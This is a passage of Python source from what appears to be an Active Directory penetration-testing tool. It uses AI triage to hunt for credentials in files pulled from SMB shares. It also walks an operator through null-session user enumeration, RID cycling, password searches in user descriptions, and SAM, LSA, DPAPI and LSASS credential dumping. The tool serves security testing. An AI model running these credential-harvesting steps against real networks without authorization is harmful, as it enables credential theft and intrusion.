    The deterministic ZIP analysis then sees the whole archive through one SMB
    connection (``SMBPersistentRangedReader.seekable_file``), paced and stoppable,
    instead of a truncated prefix it cannot open. When the remote open fails, the
    prefix is analysed as before.
    """
    common = {
        "domain": domain,
        "scope": scope,
        "candidate": candidate,
        "source_path": path,
        "file_bytes": read_result.data,
        "truncated": read_result.truncated,
        "max_bytes": max_bytes,
        "triage_service": triage_service,
        "ai_service": ai_service,
    }
    if not remote_zip:
        return pipeline_service.analyze_from_bytes(**common)
    try:
        with reader_service.open_persistent_ranged_reader(
            shell=shell,
            domain=domain,
            host=host,
            share=share,
            source_path=path,
            timeout_seconds=120,
            auth_username=auth_username,
            auth_password=auth_password,
            auth_domain=auth_domain,
        ) as persistent_reader:
            remote = persistent_reader.seekable_file(name=path)
            try:
                return pipeline_service.analyze_from_bytes(**common, zip_file_object=remote)
            finally:
                remote.close()
    except Exception as exc:  # noqa: BLE001 - the prefix analysis below still runs
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        print_warning_debug(
            f"Ranged ZIP read failed for {mark_sensitive(path, 'path')}; analysing the prefix instead."
        )
        return pipeline_service.analyze_from_bytes(**common)


def _is_zip_path(path: str) -> bool:
    """Return true when a path appears to reference a ZIP archive."""
    return str(path or "").strip().lower().endswith(".zip")


def _render_ai_oversized_skips_table(
    *,
    rows: list[tuple[str, str, str, str, str]],
) -> None:
    """Render skipped oversized prioritized files in a compact table."""
    table = Table(
        title="[bold yellow]Skipped Oversized Prioritized Files[/bold yellow]",
        header_style="bold yellow",
        box=rich.box.SIMPLE_HEAVY,
    )
    table.add_column("Host", style="cyan")
    table.add_column("Share", style="magenta")
    table.add_column("Path", style="yellow")
    table.add_column("Size", style="green")
    table.add_column("Limit", style="red")

    for host, share, path, size_text, limit_text in rows:
        table.add_row(
            mark_sensitive(host, "hostname"),
            mark_sensitive(share, "service"),
            mark_sensitive(path, "path"),
            size_text,
            limit_text,
        )
    print_panel_with_table(table, border_style=BRAND_COLORS["warning"])


def _format_size_human(num_bytes: int) -> str:
    """Format byte sizes into human-readable values for UX messages."""
    value = float(max(0, num_bytes))
    units = ["B", "KB", "MB", "GB", "TB"]
    unit_idx = 0
    while value >= 1024 and unit_idx < len(units) - 1:
        value /= 1024
        unit_idx += 1
    if unit_idx == 0:
        return f"{int(value)} {units[unit_idx]}"
    return f"{value:.2f} {units[unit_idx]}"


def _select_post_mapping_ai_scope(shell: Any) -> str | None:
    """Select triage scope after share mapping, from the scan policy's objective."""
    if policy_settings.aims_at_domain_compromise(shell):
        return "credentials"

    options = [
        "Credentials only (default)",
        "Sensitive data only",
        "Credentials + sensitive data",
        "Skip AI triage",
    ]
    selected_idx: int | None = None
    selector = getattr(shell, "_questionary_select", None)
    if callable(selector):
        selected_idx = _prompt_events.ask_as("smb.select_post_mapping_ai_scope", selector)("AI triage scope:", options, default_idx=0)
    if selected_idx is None:
        # Cancelled selection or unavailable selector defaults to credentials-only.
        return "credentials"

    if selected_idx == 1:
        return "sensitive_data"
    if selected_idx == 2:
        return "both"
    if selected_idx == 3:
        return None
    return "credentials"


def ask_for_smb_descriptions(shell: Any, *, domain: str) -> None:
    """Prompt user to search for passwords in SMB user descriptions.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
    """
    from adscan_internal.rich_output import confirm_operation

    if policy_settings.aims_at_domain_compromise(shell) and shell.domains_data[domain]["auth"] in [
        "auth",
        "pwned",
    ]:
        return

    if shell.auto:
        run_smb_descriptions(shell, domain=domain)
    else:
        from adscan_internal.cli.common import (
            resolve_effective_username_for_domain,
        )

        pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
        username = resolve_effective_username_for_domain(shell, domain)

        if _prompt_events.ask_as("smb.smb_descriptions", confirm_operation)(
            operation_name="SMB Description Password Search",
            description="Scans user description fields via SMB for exposed passwords",
            context={
                "Domain": domain,
                "PDC": pdc,
                "Username": username,
                "Protocol": "SMB/445",
                "Target Field": "User descriptions",
            },
            default=True,
            icon="🔎",
        ):
            run_smb_descriptions(shell, domain=domain)


def ask_for_smb_enum_users(shell: Any, *, domain: str) -> None:
    """Prompt user to enumerate domain users via SMB (native SAMR null session).

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
    """
    from adscan_internal.rich_output import confirm_operation

    if shell.auto:
        run_smb_null_enum_users(shell, domain=domain)
    else:
        pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
        auth_type = shell.domains_data[domain]["auth"]
        session_type_display = {
            "unauth": "Null Session (Unauthenticated)",
            "auth": "Authenticated Session",
            "pwned": "Administrative Session",
            "with_users": "With Users",
        }.get(auth_type, auth_type.capitalize())

        if _prompt_events.ask_as("smb.smb_enum_users", confirm_operation)(
            operation_name="SMB User Enumeration",
            description="Enumerates domain user accounts through SMB protocol (native SAMR)",
            context={
                "Domain": domain,
                "PDC": pdc,
                "Session Type": session_type_display,
                "Protocol": "SMB/445",
            },
            default=True,
            icon="👥",
        ):
            run_smb_null_enum_users(shell, domain=domain)


def run_ask_for_smb_scan(shell: Any, *, domain: str) -> None:
    """Prompt user to perform unauthenticated SMB service scan.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
    """
    from adscan_internal.rich_output import confirm_operation

    if shell._is_ctf_domain_pwned(domain):
        return

    if shell.auto:
        run_smb_scan(shell, domain=domain)
    else:
        pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")

        if _prompt_events.ask_as("smb.run_ask_for_smb_scan", confirm_operation)(
            operation_name="Unauthenticated SMB Scan",
            description="Performs null session, RID cycling, guest session, and shares enumeration",
            context={
                "Domain": domain,
                "PDC": pdc,
                "Protocol": "SMB/445",
            },
            default=True,
            icon="🔒",
        ):
            run_smb_scan(shell, domain=domain)


def ask_for_smb_scan(shell: Any, *, domain: str) -> None:
    """Alias for run_ask_for_smb_scan for backward compatibility."""
    return run_ask_for_smb_scan(shell, domain=domain)


def run_smb_auth_shares_from_args(shell: Any, args: str) -> None:
    """Execute authenticated SMB share enumeration from command-line arguments.

    Args:
        shell: Shell instance with domain data and helper methods.
        args: Space-separated string containing domain, username, and password.

    Usage:
        smb_auth_shares <domain> <username> <password>
        smb_auth_shares -d <domain> -u <username> -p <password>

    Both forms are permanently supported. In the flag form, a secret value
    starting with "-" needs the "=" spelling: --password=-Str0ngP@ss!
    """
    from adscan_internal.cli.repl_args import ReplArgumentParser, parse_command_args

    usage = (
        "smb_auth_shares <domain> <username> <password>  |  "
        "smb_auth_shares -d <domain> -u <username> -p <password>"
    )
    parser = ReplArgumentParser(prog="smb_auth_shares", add_help=False)
    parser.add_argument("-d", "--domain", required=True)
    parser.add_argument("-u", "--username", required=True)
    parser.add_argument("-p", "--password", required=True)

    namespace = parse_command_args(
        tokens_source=args,
        legacy_field_order=("domain", "username", "password"),
        parser=parser,
        usage=usage,
    )
    if namespace is None:
        return
    run_auth_shares(
        shell,
        domain=namespace.domain,
        username=namespace.username,
        password=namespace.password,
    )


def ask_for_smb_access(
    shell: Any,
    *,
    domain: str,
    host: str | list[str],
    username: str,
    password: str,
) -> None:
    """Prompt user to dump credentials from one or more hosts via SMB.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
        host: Target hostname/IP or list of targets.
        username: Username for authentication.
        password: Password for authentication.
    """
    hosts = [host] if isinstance(host, str) else [entry for entry in host if entry]
    if not hosts:
        return

    marked_username = mark_sensitive(username, "user")
    if len(hosts) == 1:
        marked_target = mark_sensitive(hosts[0], "hostname")
        respuesta = _prompt_events.ask_as("smb.smb_access.dump_credentials_host_smb", Confirm.ask)(
            f"Do you want to dump credentials from host {marked_target} via SMB as user {marked_username}?"
        )
    else:
        respuesta = _prompt_events.ask_as("smb.smb_access.dump_credentials_hosts_smb", Confirm.ask)(
            f"Do you want to dump credentials from {len(hosts)} hosts via SMB as user {marked_username}?"
        )
    if not respuesta:
        return

    if _prompt_events.ask_as("smb.smb_access.1_else_f_dump", Confirm.ask)(
        f"Do you want to dump the SAM credentials from {len(hosts)} host(s)?"
        if len(hosts) > 1
        else f"Do you want to dump the SAM credentials from host {mark_sensitive(hosts[0], 'hostname')}?",
        default=False,
    ):
        for target_host in hosts:
            shell.dump_sam(domain, username, password, target_host, "false")

    if _prompt_events.ask_as("smb.smb_access.1_else_f_dump_2", Confirm.ask)(
        f"Do you want to dump the LSA credentials from {len(hosts)} host(s)?"
        if len(hosts) > 1
        else f"Do you want to dump the LSA credentials from host {mark_sensitive(hosts[0], 'hostname')}?",
        default=False,
    ):
        for target_host in hosts:
            shell.dump_lsa(domain, username, password, target_host, "false")

    if _prompt_events.ask_as("smb.smb_access.1_else_f_dump_3", Confirm.ask)(
        f"Do you want to dump the DPAPI credentials from {len(hosts)} host(s)?"
        if len(hosts) > 1
        else f"Do you want to dump the DPAPI credentials from host {mark_sensitive(hosts[0], 'hostname')}?",
        default=False,
    ):
        for target_host in hosts:
            shell.dump_dpapi(domain, username, password, target_host, "false")

    for target_host in hosts:
        shell.ask_for_dump_lsass(domain, username, password, target_host, "false")


